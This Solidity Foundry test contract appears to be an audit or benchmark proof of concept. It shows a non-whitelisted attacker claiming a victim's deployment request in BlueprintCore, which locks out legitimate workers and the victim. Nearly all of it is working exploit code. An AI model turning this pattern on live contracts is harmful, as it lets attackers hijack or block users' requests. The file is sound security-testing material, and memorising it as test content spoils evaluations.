// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";
import "../src/BlueprintCore.sol";

contract Exploit_213_L04_r1 is ExhibitHarness {
    MockERC721 internal nft;
    address internal victim1;
    address internal victim2;
    address internal worker = address(0x1234567890123456789012345678901234567890);
    address internal attacker = address(0xA77AC);

    uint256 internal constant PK1 = 0xA11CE;
    uint256 internal constant PK2 = 0xB0B;

    bytes32 internal pid1;
    bytes32 internal pid2;
    bytes32 internal req1;
    bytes32 internal req2;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        victim1 = vm.addr(PK1);
        victim2 = vm.addr(PK2);
        blueprint.addWhitelistAddress(victim1);
        blueprint.addWhitelistAddress(victim2);
        nft.mint(victim1, 1);
        nft.mint(victim2, 2);

        pid1 = keccak256("project-1");
        pid2 = keccak256("project-2");
        req1 = _createWhitelistRequest(PK1, pid1, 1);
        req2 = _createWhitelistRequest(PK2, pid2, 2);

        // Before: a legitimate worker can claim a fresh deployment request.
        vm.prank(worker);
        bool okBefore = _probe(
            "claimDeployment",
            address(blueprint),
            abi.encodeWithSelector(BlueprintCore.submitDeploymentRequest.selector, pid2, req2)
        );
        assertTrue(okBefore, "legit worker claim before attack failed");

        // Attack: non-whitelisted attacker claims victim1's request.
        assertFalse(blueprint.isWhitelistUser(attacker), "attacker should not be whitelisted");
        vm.prank(attacker);
        bool accepted = blueprint.submitDeploymentRequest(pid1, req1);
        assertTrue(accepted, "attacker claim failed");
        (, address deployWorker) = blueprint.requestDeploymentStatus(req1);
        assertEq(deployWorker, attacker, "attacker is not the assigned worker");

        // After: a legitimate worker can no longer claim the victim's request.
        vm.prank(worker);
        bool okAfter = _probe(
            "claimDeployment",
            address(blueprint),
            abi.encodeWithSelector(BlueprintCore.submitDeploymentRequest.selector, pid1, req1)
        );
        assertFalse(okAfter, "legit worker claim after attack should fail");

        // Victim cannot submit proof either; only the squatted worker can.
        vm.prank(victim1);
        bool proofOk = _probe(
            "submitProof",
            address(blueprint),
            abi.encodeWithSelector(BlueprintCore.submitProofOfDeployment.selector, pid1, req1, "proof")
        );
        assertFalse(proofOk, "victim should not be able to submit proof");
    }

    function _createWhitelistRequest(uint256 pk, bytes32 pid, uint256 tokenId)
        private
        returns (bytes32 requestID)
    {
        string memory prop = "base64Proposal";
        string memory url = "app.crestal.network";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);
        requestID = blueprint.createAgentWithWhitelistUsersWithSig(
            pid, prop, address(0), url, tokenId, sig
        );
    }
}
